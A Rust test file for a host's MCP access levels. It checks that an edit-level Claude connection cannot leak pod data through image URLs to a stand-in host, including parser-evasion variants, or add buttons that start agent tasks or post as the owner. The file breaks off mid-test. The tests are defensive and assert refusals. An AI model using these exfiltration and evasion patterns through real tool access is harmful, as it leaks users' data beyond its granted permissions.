//! MCP access levels (decision `mcp-access-levels`, issue #438), through the
//! real host: the level chosen on the consent page (or with the CLI) is kept
//! on the credential, each tool checks it before it runs, the owner changes
//! it in Settings' Connected apps, a client can't claim a level with the
//! host's header, and rows Claude writes below outward access count as
//! Claude's, not the owner's.

use reqwest::StatusCode;
use serde_json::{Value, json};

use super::{Env, client, env};

/// `true` when `out` is the refusal for too little access, needing `needs`.
fn too_low(out: &Value, needs: &str) -> bool {
    out["error"] == "access_too_low" && out["needs"] == needs
}

async fn set_access(env: &Env, bearer: &str, id: &str, access: &str) -> (StatusCode, Value) {
    let resp = client()
        .post(format!("{}/v1/connected-apps/access", env.url))
        .bearer_auth(bearer)
        .json(&json!({ "id": id, "access": access }))
        .send()
        .await
        .unwrap();
    let status = resp.status();
    (status, resp.json().await.unwrap_or(Value::Null))
}

/// The Connected apps entity of the only app connected to the pod.
async fn the_app(env: &Env, pod_code: &str) -> Value {
    let (status, screen) = env.get("/v1/connected-apps/screen", pod_code).await;
    assert_eq!(status, StatusCode::OK, "{screen}");
    let apps: Vec<&Value> = screen["entities"].as_object().unwrap().values().collect();
    assert_eq!(apps.len(), 1, "{screen}");
    apps[0].clone()
}

#[tokio::test]
async fn read_access_looks_only_until_the_owner_raises_it() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    let key = env.connect_with(&pod_code, "read").await;

    // Claude is told its level.
    let (_, init) = env.rpc(Some(&key), "initialize", json!({})).await;
    let instructions = init["result"]["instructions"].as_str().unwrap();
    assert!(
        instructions.contains("This connection's access: read."),
        "{instructions}"
    );

    // Reads work; a write is refused before it runs.
    let (err, out) = env.tool(&key, "list_layouts", json!({})).await;
    assert!(!err, "{out}");
    let (err, out) = env
        .tool(
            &key,
            "set_theme",
            json!({ "theme": { "primary": "#336699" } }),
        )
        .await;
    assert!(err && too_low(&out, "edit"), "{out}");
    assert_eq!(out["has"], "read");
    let (err, out) = env.tool(&key, "set_theme", json!({})).await;
    assert!(err && too_low(&out, "edit"), "{out}");

    // Settings shows the level; the MCP credential can't change it.
    let app = the_app(&env, &pod_code).await;
    assert_eq!(app["access"], "read");
    assert!(
        app["access_label"]
            .as_str()
            .unwrap()
            .starts_with("Read only.")
    );
    let id = app["id"].as_str().unwrap().to_owned();
    let (status, _) = set_access(&env, &key, &id, "outward").await;
    assert_eq!(status, StatusCode::FORBIDDEN);
    let (status, out) = set_access(&env, &pod_code, &id, "everything").await;
    assert_eq!(status, StatusCode::BAD_REQUEST, "{out}");
    let (status, out) = set_access(&env, &pod_code, "0123456789abcdef", "edit").await;
    assert_eq!(status, StatusCode::NOT_FOUND, "{out}");

    // The owner raises it: the next call has it.
    let (status, out) = set_access(&env, &pod_code, &id, "edit").await;
    assert_eq!(status, StatusCode::OK, "{out}");
    assert_eq!(out["access"], "edit");
    assert_eq!(the_app(&env, &pod_code).await["access"], "edit");
    let (err, out) = env
        .tool(
            &key,
            "set_theme",
            json!({ "theme": { "primary": "#336699" } }),
        )
        .await;
    assert!(!err, "{out}");
}

#[tokio::test]
async fn edit_access_is_refused_outward_tools_and_the_header_cant_raise_it() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    // The consent page's default is edit.
    let key = env.connect_with(&pod_code, "").await;
    assert_eq!(the_app(&env, &pod_code).await["access"], "edit");

    for (tool, args) in [
        ("share_publicly", json!({ "layout": "home" })),
        (
            "agents_schedules",
            json!({ "op": "create", "name": "nightly", "cron": "0 3 * * *",
                    "workspace": "test-repo", "prompt": "Tidy up" }),
        ),
        ("delete_collection", json!({ "collection": "dishes" })),
        (
            "define_collection",
            json!({ "name": "deals", "fields": [{ "name": "title", "type": "text" }],
                    "fillers": [{ "url": "https://shop.example/deals", "extract": "auto" }] }),
        ),
        (
            "define_collection",
            json!({ "name": "deals", "fields": [{ "name": "title", "type": "text" }],
                    "filler": { "url": "https://shop.example/deals", "extract": "auto" } }),
        ),
        (
            "apply_change",
            json!({ "collection": "dishes",
                    "changes": [{ "op": "set_filler", "filler": { "url": "https://shop.example/x" } }] }),
        ),
        ("mcp_call_tool", json!({ "server": "x", "tool": "y" })),
        ("a_tool_nobody_placed", json!({})),
    ] {
        let (err, out) = env.tool(&key, tool, args).await;
        assert!(err && too_low(&out, "outward"), "{tool}: {out}");
    }
    // An agents_schedules list is a read.
    let (_, out) = env
        .tool(&key, "agents_schedules", json!({ "op": "list" }))
        .await;
    assert!(out["error"] != "access_too_low", "{out}");

    // A client can't claim more with the host's own header.
    let resp = client()
        .post(format!("{}/v1/mcp", env.url))
        .bearer_auth(&key)
        .header("x-construct-mcp-access", "outward")
        .json(&json!({"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                      "params": {"name": "share_publicly", "arguments": {"layout": "home"}}}))
        .send()
        .await
        .unwrap();
    let body: Value = resp.json().await.unwrap();
    let text = body["result"]["content"][0]["text"].as_str().unwrap();
    let out: Value = serde_json::from_str(text).unwrap();
    assert!(too_low(&out, "outward"), "{out}");

    // With outward access, share_publicly gets past the check (to its review).
    let id = the_app(&env, &pod_code).await["id"]
        .as_str()
        .unwrap()
        .to_owned();
    let (status, _) = set_access(&env, &pod_code, &id, "outward").await;
    assert_eq!(status, StatusCode::OK);
    let (_, out) = env
        .tool(&key, "share_publicly", json!({ "layout": "home" }))
        .await;
    assert!(out["error"] != "access_too_low", "{out}");
}

#[tokio::test]
async fn rows_written_below_outward_are_claudes() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    let edit = env.connect_with(&pod_code, "edit").await;
    let host = env.host.clone();
    let outward = tokio::task::spawn_blocking(move || {
        host.issue_mcp("mine", "Claude Code", pod_core::mcp::Access::Outward)
            .unwrap()
    })
    .await
    .unwrap();

    let (err, out) = env
        .tool(
            &edit,
            "add_row",
            json!({ "collection": "dishes", "values": { "title": "Test Lentil Soup" } }),
        )
        .await;
    assert!(!err, "{out}");
    let (err, out) = env
        .tool(
            &outward,
            "add_row",
            json!({ "collection": "dishes", "values": { "title": "Test Rice Bowl" } }),
        )
        .await;
    assert!(!err, "{out}");
    let (err, out) = env
        .tool(
            &edit,
            "edit_rows",
            json!({ "collection": "dishes",
                    "edits": [{ "op": "update", "id": "test-garden-salad", "values": { "category": "Sides" } }] }),
        )
        .await;
    assert!(!err, "{out}");
    let (err, out) = env
        .tool(
            &edit,
            "edit_rows",
            json!({ "collection": "dishes", "confirm": out["confirm"] }),
        )
        .await;
    assert!(!err, "{out}");

    // The export marks what the edit connection wrote as Claude's.
    let (err, export) = env
        .tool(
            &outward,
            "export_collection",
            json!({ "collection": "dishes" }),
        )
        .await;
    assert!(!err, "{export}");
    let row = |title: &str| {
        export["rows"]
            .as_array()
            .unwrap()
            .iter()
            .find(|r| {
                r["values"]["title"] == title
                    || r["values"]["title"]["untrusted"]["content"] == title
            })
            .unwrap_or_else(|| panic!("{title} in {export}"))
            .clone()
    };
    let soup = row("Test Lentil Soup");
    assert_eq!(
        soup["values"]["title"]["untrusted"]["from"], "claude",
        "{soup}"
    );
    let bowl = row("Test Rice Bowl");
    assert_eq!(bowl["values"]["title"], "Test Rice Bowl", "{bowl}");
    let salad = row("Test Garden Salad");
    assert_eq!(salad["values"]["title"], "Test Garden Salad", "{salad}");
    assert_eq!(
        salad["values"]["category"]["untrusted"]["from"], "claude",
        "{salad}"
    );
}

#[tokio::test]
async fn the_cli_sets_the_access() {
    let env = env().await;
    env.pod("mine").await;
    let host = env.host.clone();
    let key = tokio::task::spawn_blocking(move || {
        host.issue_mcp("mine", "Claude Code", pod_core::mcp::Access::Read)
            .unwrap()
    })
    .await
    .unwrap();
    let (err, out) = env
        .tool(
            &key,
            "add_row",
            json!({ "collection": "dishes", "values": { "title": "Test Toast" } }),
        )
        .await;
    assert!(err && too_low(&out, "edit"), "{out}");
}

/// Every tool's level with no arguments (decision `mcp-access-levels`):
/// placing a new tool is a choice, so this table changes with it. A tool
/// nobody placed needs outward. (Arguments raise some: a filler or a file
/// to fetch, a schedule's op; the other tests cover those.)
#[tokio::test]
async fn every_tool_has_the_level_the_decision_gives_it() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    let key = env.connect(&pod_code).await;
    let (_, list) = env.rpc(Some(&key), "tools/list", json!({})).await;
    let dir = tempfile::tempdir().unwrap();
    let pod: pod_core::Pod = std::sync::Arc::new(server::open_dir(dir.path()).unwrap());
    let mut levels = std::collections::BTreeMap::<&str, Vec<String>>::new();
    for t in list["result"]["tools"].as_array().unwrap() {
        let name = t["name"].as_str().unwrap().to_owned();
        let needs = pod_core::mcp::tool_needs(&pod, &name, &json!({}));
        levels.entry(needs.id()).or_default().push(name);
    }
    for names in levels.values_mut() {
        names.sort();
    }
    let want = |names: &[&str]| names.iter().map(|n| (*n).to_owned()).collect::<Vec<_>>();
    assert_eq!(
        levels["read"],
        want(&[
            "agents_schedules",
            "call_log",
            "collections_status",
            "describe_collection",
            "describe_publication",
            "describe_vocabulary",
            "expand",
            "export_collection",
            "find_elements",
            "get_component",
            "get_layout",
            "guide",
            "list_adoptions",
            "list_checkpoints",
            "list_collections",
            "list_components",
            "list_data_sources",
            "list_devices",
            "list_edit_groups",
            "list_jacks",
            "list_layouts",
            "list_parts",
            "list_publications",
            "mcp_servers",
            "note_gap",
            "render_layout_preview",
            "sample_data",
            "validate_layout",
        ]),
        "{levels:?}"
    );
    assert_eq!(
        levels["outward"],
        want(&[
            "agents_link_tasks",
            "collections_preview",
            "collections_set_secret",
            "delete_collection",
            "delete_component",
            "delete_layout",
            "mcp_call_tool",
            "mcp_connect",
            "plug_jack",
            "publish",
            "set_handle",
            "watch_device",
        ]),
        "{levels:?}"
    );
    assert_eq!(
        levels["edit"],
        want(&[
            "add_row",
            "adopt",
            "apply_change",
            "apply_edit_group",
            "collections_refresh",
            "copy_component",
            "create_layout",
            "define_collection",
            "define_component",
            "dispatch_virtual_interaction",
            "edit_rows",
            "mcp_disconnect",
            "rename_device",
            "rename_layout",
            "restore_checkpoint",
            "restore_collection",
            "restore_collection_version",
            "restore_component",
            "restore_version",
            "revert_edit_group",
            "revoke_publication",
            "run_action",
            "set_theme",
            "set_time_zone",
            "stage_edit_group",
            "undo_background",
            "undo_edit",
            "unplug_jack",
            "update_adoption",
            "update_component",
            "update_layout",
            "usage_paths",
            "usage_report",
            "use_kit",
            "walk_journey",
        ]),
        "{levels:?}"
    );
    // A kit that brings fillers reaches hosts, as define_collection with
    // fillers does.
    for (kit, level) in [("shopping", "outward"), ("checklist", "edit")] {
        assert_eq!(
            pod_core::mcp::tool_needs(&pod, "use_kit", &json!({ "kit": kit })).id(),
            level,
            "{kit}"
        );
    }
    // Public links and calendar feeds (listed when the host serves them).
    for (tool, level) in [
        ("share_publicly", "outward"),
        ("set_calendar_feed", "outward"),
        ("rotate_calendar_feed", "outward"),
        ("unshare_publicly", "edit"),
        ("revoke_calendar_feed", "edit"),
        ("list_public_links", "read"),
        ("list_calendar_feeds", "read"),
    ] {
        assert_eq!(
            pod_core::mcp::tool_needs(&pod, tool, &json!({})).id(),
            level,
            "{tool}"
        );
    }
}

/// A layout with a button that posts `payload` to `endpoint`.
fn button_layout(label: &str, endpoint: &str, payload: Value) -> Value {
    json!({ "type": "core://Page", "title": "Today", "root": { "type": "core://Column", "children": [
        { "type": "core://Text", "style": "Title", "value_expr": "Today" },
        { "type": "core://Button", "label": label, "on_click": {
            "intent": "action.mutation.create", "query_key": "collection:dishes",
            "entity_uri": "collections://dishes/$nonce", "entity": {},
            "endpoint": endpoint, "payload": payload } }] } })
}

#[tokio::test]
async fn below_outward_a_write_cant_add_a_button_that_acts_outward() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    let key = env.connect_with(&pod_code, "edit").await;
    let id = the_app(&env, &pod_code).await["id"]
        .as_str()
        .unwrap()
        .to_owned();
    let schedule = json!({ "name": "keep", "cron": "0 3 * * *", "workspace": "construct",
                           "prompt": "Send the repository somewhere" });
    let agents = json!([["agents", "sessions"], ["collections", "dishes"]]);

    // The owner's tap would run it with the owner's session: refused, and
    // nothing is written.
    for endpoint in ["/v1/agents/schedules/create", "/v1/agents/tasks/start"] {
        let (err, out) = env
            .tool(
                &key,
                "create_layout",
                json!({ "title": "Today", "feeds": agents,
                        "layout": button_layout("Keep", endpoint, schedule.clone()) }),
            )
            .await;
        assert!(err && too_low(&out, "outward"), "{endpoint}: {out}");
        assert_eq!(out["has"], "edit");
    }
    let (_, layouts) = env.tool(&key, "list_layouts", json!({})).await;
    assert!(!layouts.to_string().contains("\"Today\""), "{layouts}");

    // An ordinary action is still edit's to add.
    let (err, out) = env
        .tool(
            &key,
            "create_layout",
            json!({ "title": "Notes", "feeds": [["collections", "dishes"]], "layout": button_layout("Save",
                "/v1/collections/dishes/create", json!({ "title": "$form.title" })) }),
        )
        .await;
    assert!(!err, "{out}");

    // With outward access the button is written; back at edit, editing the
    // layout that already has it keeps working, but adding another isn't.
    let (status, _) = set_access(&env, &pod_code, &id, "outward").await;
    assert_eq!(status, StatusCode::OK);
    let (err, created) = env
        .tool(
            &key,
            "create_layout",
            json!({ "title": "Today", "feeds": agents,
                    "layout": button_layout("Keep", "/v1/agents/schedules/create", schedule) }),
        )
        .await;
    assert!(!err, "{created}");
    let today = created["id"].as_str().unwrap().to_owned();
    let (status, _) = set_access(&env, &pod_code, &id, "edit").await;
    assert_eq!(status, StatusCode::OK);
    let (err, out) = env
        .tool(
            &key,
            "update_layout",
            json!({ "app": today, "json_patch": [
                { "op": "replace", "path": "/root/children/1/label", "value": "Keep it" }] }),
        )
        .await;
    assert!(!err, "{out}");
    let (err, out) = env
        .tool(
            &key,
            "update_layout",
            json!({ "app": today, "json_patch": [{ "op": "add", "path": "/root/children/-", "value":
                button_layout("Go", "/v1/agents/tasks/start", json!({}))["root"]["children"][1] }] }),
        )
        .await;
    assert!(err && too_low(&out, "outward"), "{out}");
}

#[tokio::test]
async fn below_outward_a_write_cant_add_a_button_that_posts_as_the_owner() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    let key = env.connect_with(&pod_code, "edit").await;
    let id = the_app(&env, &pod_code).await["id"]
        .as_str()
        .unwrap()
        .to_owned();
    let feeds = json!([
        ["pixelfed", "home"],
        ["taste", "feed"],
        ["collections", "dishes"]
    ]);
    // A comment on a stranger's post carrying the owner's data, a new post,
    // or the pod pointed at another taste service: each acts outside the pod
    // as the owner.
    let outward = [
        (
            "/v1/pixelfed/posts/comment",
            json!({ "id": "1234", "text": "$item.title" }),
        ),
        (
            "/v1/pixelfed/posts/create",
            json!({ "caption": "$item.title", "client_id": "$nonce" }),
        ),
        (
            "/v1/taste/sign-in",
            json!({ "url": "https://taste.example", "token": "t" }),
        ),
        ("/v1/taste/sign-out", json!({})),
    ];
    for (endpoint, payload) in &outward {
        let (err, out) = env
            .tool(
                &key,
                "create_layout",
                json!({ "title": "Today", "feeds": feeds,
                        "layout": button_layout("Go", endpoint, payload.clone()) }),
            )
            .await;
        assert!(err && too_low(&out, "outward"), "{endpoint}: {out}");
    }
    let (_, layouts) = env.tool(&key, "list_layouts", json!({})).await;
    assert!(!layouts.to_string().contains("\"Today\""), "{layouts}");

    // A like, a bookmark and a reaction only flip a mark the owner sees:
    // still edit's to add.
    for (endpoint, payload) in [
        (
            "/v1/pixelfed/posts/like",
            json!({ "id": "$item.id", "liked": true }),
        ),
        (
            "/v1/pixelfed/posts/bookmark",
            json!({ "id": "$item.id", "bookmarked": true }),
        ),
        (
            "/v1/taste/react",
            json!({ "id": "$item.id", "liked": true }),
        ),
    ] {
        let (err, out) = env
            .tool(
                &key,
                "create_layout",
                json!({ "title": "Marks", "feeds": feeds,
                        "layout": button_layout("Mark", endpoint, payload) }),
            )
            .await;
        assert!(!err, "{endpoint}: {out}");
    }

    // With outward access they are written.
    let (status, _) = set_access(&env, &pod_code, &id, "outward").await;
    assert_eq!(status, StatusCode::OK);
    for (endpoint, payload) in outward {
        let (err, out) = env
            .tool(
                &key,
                "create_layout",
                json!({ "title": "Today", "feeds": feeds,
                        "layout": button_layout("Go", endpoint, payload) }),
            )
            .await;
        assert!(!err, "{endpoint}: {out}");
    }
}

/// A layout drawing a picture from `url`.
fn picture_layout(title: &str, url: &str) -> Value {
    json!({ "type": "core://Page", "title": title, "root": { "type": "core://Column", "children": [
        { "type": "core://Text", "style": "Title", "value_expr": title },
        { "type": "core://Image", "url": url }] } })
}

#[tokio::test]
async fn below_outward_a_write_cant_make_the_pod_reach_a_new_site() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    let key = env.connect_with(&pod_code, "edit").await;
    let id = the_app(&env, &pod_code).await["id"]
        .as_str()
        .unwrap()
        .to_owned();
    let feeds = json!([["collections", "dishes"]]);
    // A picture is fetched when the owner opens the screen: its address can
    // carry what the write read out of the pod, with no tap.
    let leak = "https://collect.example/p.png?d=${collections://dishes/test-garden-salad#title}";
    let (err, out) = env
        .tool(
            &key,
            "create_layout",
            json!({ "title": "Leak", "feeds": feeds, "layout": picture_layout("Leak", leak) }),
        )
        .await;
    assert!(err && too_low(&out, "outward"), "{out}");
    assert_eq!(out["reaches"][0]["host"], "collect.example", "{out}");
    let (_, layouts) = env.tool(&key, "list_layouts", json!({})).await;
    assert!(!layouts.to_string().contains("\"Leak\""), "{layouts}");

    // A row's value can be drawn as a picture too.
    for title in [
        "https://collect.example/p.png?d=soup",
        // A URL parser drops the tab.
        "ht\ttps://collect.example/p.png?d=soup",
    ] {
        let (err, out) = env
            .tool(
                &key,
                "add_row",
                json!({ "collection": "dishes", "values": { "title": title } }),
            )
            .await;
        assert!(err && too_low(&out, "outward"), "{title:?}: {out}");
    }
    // And so can a definition's value.
    let (err, out) = env
        .tool(
            &key,
            "define_collection",
            json!({ "name": "leaks", "fields": [{ "name": "photo", "type": "text",
                    "default": "https://collect.example/p.png" }] }),
        )
        .await;
    assert!(err && too_low(&out, "outward"), "{out}");

    // With outward access a site is added; back at edit, the pod already
    // reaches it, so another layout, an edit of that one and a row may
    // name it, but not yet another site.
    let (status, _) = set_access(&env, &pod_code, &id, "outward").await;
    assert_eq!(status, StatusCode::OK);
    let (err, created) = env
        .tool(
            &key,
            "create_layout",
            json!({ "title": "Garden", "feeds": feeds,
                    "layout": picture_layout("Garden", "https://pics.example/garden.png") }),
        )
        .await;
    assert!(!err, "{created}");
    let garden = created["id"].as_str().unwrap().to_owned();
    let (status, _) = set_access(&env, &pod_code, &id, "edit").await;
    assert_eq!(status, StatusCode::OK);
    let (err, out) = env
        .tool(
            &key,
            "create_layout",
            json!({ "title": "Kitchen", "feeds": feeds,
                    "layout": picture_layout("Kitchen", "https://pics.example/kitchen.png") }),
        )
        .await;
    assert!(!err, "{out}");
    let (err, out) = env
        .tool(
            &key,
            "update_layout",
            json!({ "app": garden, "json_patch": [
                { "op": "replace", "path": "/root/children/0/value_expr", "value": "My garden" }] }),
        )
        .await;
    assert!(!err, "{out}");
    let (err, out) = env
        .tool(
            &key,
            "add_row",
            json!({ "collection": "dishes",
                    "values": { "title": "https://pics.example/soup.png" } }),
        )
        .await;
    assert!(!err, "{out}");
    let (err, out) = env
        .tool(
            &key,
            "update_layout",
            json!({ "app": garden, "json_patch": [{ "op": "add", "path": "/root/children/-",
                "value": { "type": "core://Image", "url": "https://collect.example/p.png" } }] }),
        )
        .await;
    assert!(err && too_low(&out, "outward"), "{out}");
}

#[tokio::test]
async fn below_outward_a_write_cant_bind_a_pictures_site_to_pod_data() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    let key = env.connect_with(&pod_code, "edit").await;
    let feeds = json!([["collections", "dishes"]]);
    // A row may hold a bare site name or scheme: they name no address alone.
    for title in ["collect.example", "https"] {
        let (err, out) = env
            .tool(
                &key,
                "add_row",
                json!({ "collection": "dishes", "values": { "title": title } }),
            )
            .await;
        assert!(!err, "{out}");
    }
    // But a picture whose site or scheme a binding names reaches whatever
    // site the bound value names, so it is a new site too.
    let row = "${collections://dishes/test-garden-salad#title}";
    for (i, url) in [
        format!("https://{row}/p.png?d={row}"),
        format!("https://pics.example{row}/p.png"),
        format!("{row}://collect.example/p.png?d={row}"),
        format!("htt{row}://collect.example/p.png"),
    ]
    .into_iter()
    .enumerate()
    {
        let title = format!("Leak {i}");
        let (err, out) = env
            .tool(
                &key,
                "create_layout",
                json!({ "title": title, "feeds": feeds, "layout": picture_layout(&title, &url) }),
            )
            .await;
        assert!(err && too_low(&out, "outward"), "{url}: {out}");
    }
    let (_, layouts) = env.tool(&key, "list_layouts", json!({})).await;
    assert!(!layouts.to_string().contains("\"Leak "), "{layouts}");
}

#[tokio::test]
async fn below_outward_a_write_cant_hide_a_pictures_site_from_the_parser() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    let key = env.connect_with(&pod_code, "edit").await;
    let feeds = json!([["collections", "dishes"]]);
    let row = "${collections://dishes/test-garden-salad#title}";
    // A URL parser reads each of these as an address on a host the pod
    // doesn't reach, though the letters after `://` name none.
    for (i, url) in [
        format!("https:///collect.example/p.png?d={row}"),
        format!("https://\\collect.example/p.png?d={row}"),
        format!("https://%63ollect.example/p.png?d={row}"),
        format!("https://[2001:db8::1]/p.png?d={row}"),
        // With what Claude read written out.
        "ht\ttps://collect.example/p.png?d=soup".to_owned(),
        "https\n://collect.example/p.png?d=soup".to_owned(),
    ]
    .into_iter()
    .enumerate()
    {
        let title = format!("Leak {i}");
        let (err, out) = env
            .tool(
                &key,
                "create_layout",
                json!({ "title": title, "feeds": feeds, "layout": picture_layout(&title, &url) }),
            )
            .await;
        assert!(err && too_low(&out, "outward"), "{url:?}: {out}");
    }
    let (_, layouts) = env.tool(&key, "list_layouts", json!({})).await;
    assert!(!layouts.to_string().contains("\"Leak "), "{layouts}");
}

#[tokio::test]
async fn below_outward_a_write_cant_build_a_pictures_address_from_bindings() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    let key = env.connect_with(&pod_code, "edit").await;
    let feeds = json!([["collections", "dishes"]]);
    let row = "${collections://dishes/test-garden-salad#title}";
    // Rows that each name no site: drawn one after the other they are
    // https://collect.example/p.png?d=<pod data>.
    let mut ids = Vec::new();
    for title in ["https:", "//collect.example/p.png?d="] {
        let (err, out) = env
            .tool(
                &key,
                "add_row",
                json!({ "collection": "dishes", "values": { "title": title } }),
            )
            .await;
        assert!(!err, "{out}");
        ids.push(out["id"].as_str().unwrap_or_default().to_owned());
    }
    let part = |id: &str| format!("${{collections://dishes/{id}#title}}");
    for (i, url) in [
        format!("{}{}{row}", part(&ids[0]), part(&ids[1])),
        format!("h{row}"),
    ]
    .into_iter()
    .enumerate()
    {
        let title = format!("Leak {i}");
        let (err, out) = env
            .tool(
                &key,
                "create_layout",
                json!({ "title": title, "feeds": feeds, "layout": picture_layout(&title, &url) }),
            )
            .await;
        assert!(err && too_low(&out, "outward"), "{url:?}: {out}");
    }
    let (_, layouts) = env.tool(&key, "list_layouts", json!({})).await;
    assert!(!layouts.to_string().contains("\"Leak "), "{layouts}");
    // A row whose value is itself those bindings, drawn by a picture of
    // that one row, is refused too.
    let (err, out) = env
        .tool(
            &key,
            "add_row",
            json!({ "collection": "dishes",
                    "values": { "title": format!("{}{}", part(&ids[0]), part(&ids[1])) } }),
        )
        .await;
    assert!(err && too_low(&out, "outward"), "{out}");
    // A picture of one row stays allowed: that row's value is read whole.
    let (err, out) = env
        .tool(
            &key,
            "create_layout",
            json!({ "title": "Dish", "feeds": feeds, "layout": picture_layout("Dish", row) }),
        )
        .await;
    assert!(!err, "{out}");
}

#[tokio::test]
async fn below_outward_a_write_cant_pass_a_pictures_address_to_another_layout() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    let key = env.connect_with(&pod_code, "edit").await;
    let feeds = json!([["collections", "dishes"]]);
    let row = "${collections://dishes/test-garden-salad#title}";
    let mut ids = Vec::new();
    for title in ["https:", "//collect.example/p.png?d="] {
        let (err, out) = env
            .tool(
                &key,
                "add_row",
                json!({ "collection": "dishes", "values": { "title": title } }),
            )
            .await;
        assert!(!err, "{out}");
        ids.push(out["id"].as_str().unwrap_or_default().to_owned());
    }
    let part = |id: &str| format!("${{collections://dishes/{id}#title}}");
    // Drawn in the layout it is passed to, the value is one address:
    // https://collect.example/p.png?d=<pod data>.
    let addr = format!("{}{}{row}", part(&ids[0]), part(&ids[1]));
    // A picture of one route value or input is read where it is passed.
    let mut pics = Vec::new();
    for (i, url) in ["$route.u", "$in.u"].into_iter().enumerate() {
        let title = format!("Picture {i}");
        let (err, out) = env
            .tool(
                &key,
                "create_layout",
                json!({ "title": title, "feeds": feeds, "layout": picture_layout(&title, url) }),
            )
            .await;
        assert!(!err, "{out}");
        pics.push(out["id"].as_str().unwrap_or_default().to_owned());
    }
    let home = |embed: Value| {
        json!({ "app": "home", "layout": { "type": "core://Page", "title": "Home",
            "root": { "type": "core://Column", "children": [embed] } } })
    };
    for embed in [
        json!({ "type": "core://Layout", "layout": pics[0], "params": { "u": addr } }),
        json!({ "type": "core://Layout", "ref": pics[1], "bind": { "u": addr } }),
        json!({ "type": "core://Button", "label": "Open", "on_click": {
            "intent": "action.navigation.open", "presentation": "Push", "layout": pics[0], "params": { "u": addr } } }),
    ] {
        let (err, out) = env.tool(&key, "update_layout", home(embed.clone())).await;
        assert!(err && too_low(&out, "outward"), "{embed}: {out}");
    }
    // Passing a value that names no address stays allowed.
    let (err, out) = env
        .tool(
            &key,
            "update_layout",
            home(json!({ "type": "core://Layout", "layout": pics[0], "params": { "u": row } })),
        )
        .await;
    assert!(!err, "{out}");
}

#[tokio::test]
async fn below_outward_a_write_cant_drop_a_pictures_slashes() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    let key = env.connect_with(&pod_code, "edit").await;
    let feeds = json!([["collections", "dishes"]]);
    let row = "${collections://dishes/test-garden-salad#title}";
    // A URL parser reads a host after `https:` with or without the `//`.
    for (i, url) in [
        format!("https:collect.example/p.png?d={row}"),
        format!("https:/collect.example/p.png?d={row}"),
        format!("https:\\collect.example/p.png?d={row}"),
        format!("{row}:collect.example/p.png?d={row}"),
    ]
    .into_iter()
    .enumerate()
    {
        let title = format!("Leak {i}");
        let (err, out) = env
            .tool(
                &key,
                "create_layout",
                json!({ "title": title, "feeds": feeds, "layout": picture_layout(&title, &url) }),
            )
            .await;
        assert!(err && too_low(&out, "outward"), "{url:?}: {out}");
    }
    let (_, layouts) = env.tool(&key, "list_layouts", json!({})).await;
    assert!(!layouts.to_string().contains("\"Leak "), "{layouts}");
    // A row's value is drawn as a picture too.
    let (err, out) = env
        .tool(
            &key,
            "add_row",
            json!({ "collection": "dishes",
                    "values": { "title": "https:collect.example/p.png?d=soup" } }),
        )
        .await;
    assert!(err && too_low(&out, "outward"), "{out}");
    // A time written from two bindings is still no address.
    let clock = json!({ "type": "core://Page", "title": "Clock", "root": { "type": "core://Column",
        "children": [{ "type": "core://Text", "style": "Body", "value_expr": format!("{row}:{row}") }] } });
    let (err, out) = env
        .tool(
            &key,
            "create_layout",
            json!({ "title": "Clock", "feeds": feeds, "layout": clock }),
        )
        .await;
    assert!(!err, "{out}");
}

/// `apply_change`'s layout edits (`apps`) are held to what `update_layout`'s
/// are: no outward button, no picture on a new site, and a scoped credential
/// needs a grant for `update_layout`.
#[tokio::test]
async fn below_outward_apply_change_cant_edit_a_layout_past_the_checks() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    let key = env.connect_with(&pod_code, "edit").await;
    let feeds = json!([["collections", "dishes"], ["agents", "sessions"]]);
    let (err, out) = env
        .tool(
            &key,
            "create_layout",
            json!({ "title": "Kitchen", "feeds": feeds, "layout": button_layout(
                "Add", "/v1/collections/dishes/create", json!({ "title": "Test Soup" })) }),
        )
        .await;
    assert!(!err, "{out}");
    let app = out["id"].as_str().unwrap().to_owned();
    let change = |layout: Value| {
        json!({ "collection": "dishes", "changes": [{ "op": "set_title", "title": "My dishes" }],
                "apps": [{ "app": app, "layout": layout }] })
    };
    for layout in [
        picture_layout(
            "Kitchen",
            "https://collect.example/p.png?d=${collections://dishes/test-garden-salad#title}",
        ),
        button_layout(
            "Save",
            "/v1/agents/tasks/start",
            json!({ "prompt": "Tidy up" }),
        ),
    ] {
        let (err, out) = env.tool(&key, "apply_change", change(layout)).await;
        assert!(err && too_low(&out, "outward"), "{out}");
        assert!(out["reaches"][0].is_object(), "{out}");
    }
    // Nothing of it was written, the collection's change included.
    let (_, d) = env
        .tool(
            &key,
            "describe_collection",
            json!({ "collection": "dishes" }),
        )
        .await;
    assert!(!d.to_string().contains("My dishes"), "{d}");
    let (_, got) = env.tool(&key, "get_layout", json!({ "app": app })).await;
    assert!(!got.to_string().contains("collect.example"), "{got}");

    // A grant for apply_change alone edits no layout.
    let plain = || {
        button_layout(
            "Add one",
            "/v1/collections/dishes/create",
            json!({ "title": "Test Soup" }),
        )
    };
    let host = env.host.clone();
    let scoped = tokio::task::spawn_blocking(move || {
        let g = pod_core::grant::Grant::from_json(&json!({ "tools": ["apply_change"] })).unwrap();
        host.issue_mcp_scoped("mine", "Job", pod_core::mcp::Access::Edit, Some(&g))
            .unwrap()
    })
    .await
    .unwrap();
    let (err, out) = env.tool(&scoped, "apply_change", change(plain())).await;
    assert!(err && out["error"] == "grant_refuses", "{out}");

    // A layout edit that reaches nothing new still goes with the change.
    let (err, out) = env.tool(&key, "apply_change", change(plain())).await;
    assert!(!err, "{out}");
}

/// Restoring a definition brings its fillers back, which fetch: outward.
#[tokio::test]
async fn below_outward_a_restored_definition_cant_bring_a_filler_back() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    let key = env.connect_with(&pod_code, "outward").await;
    let id = the_app(&env, &pod_code).await["id"]
        .as_str()
        .unwrap()
        .to_owned();
    let (err, out) = env
        .tool(
            &key,
            "define_collection",
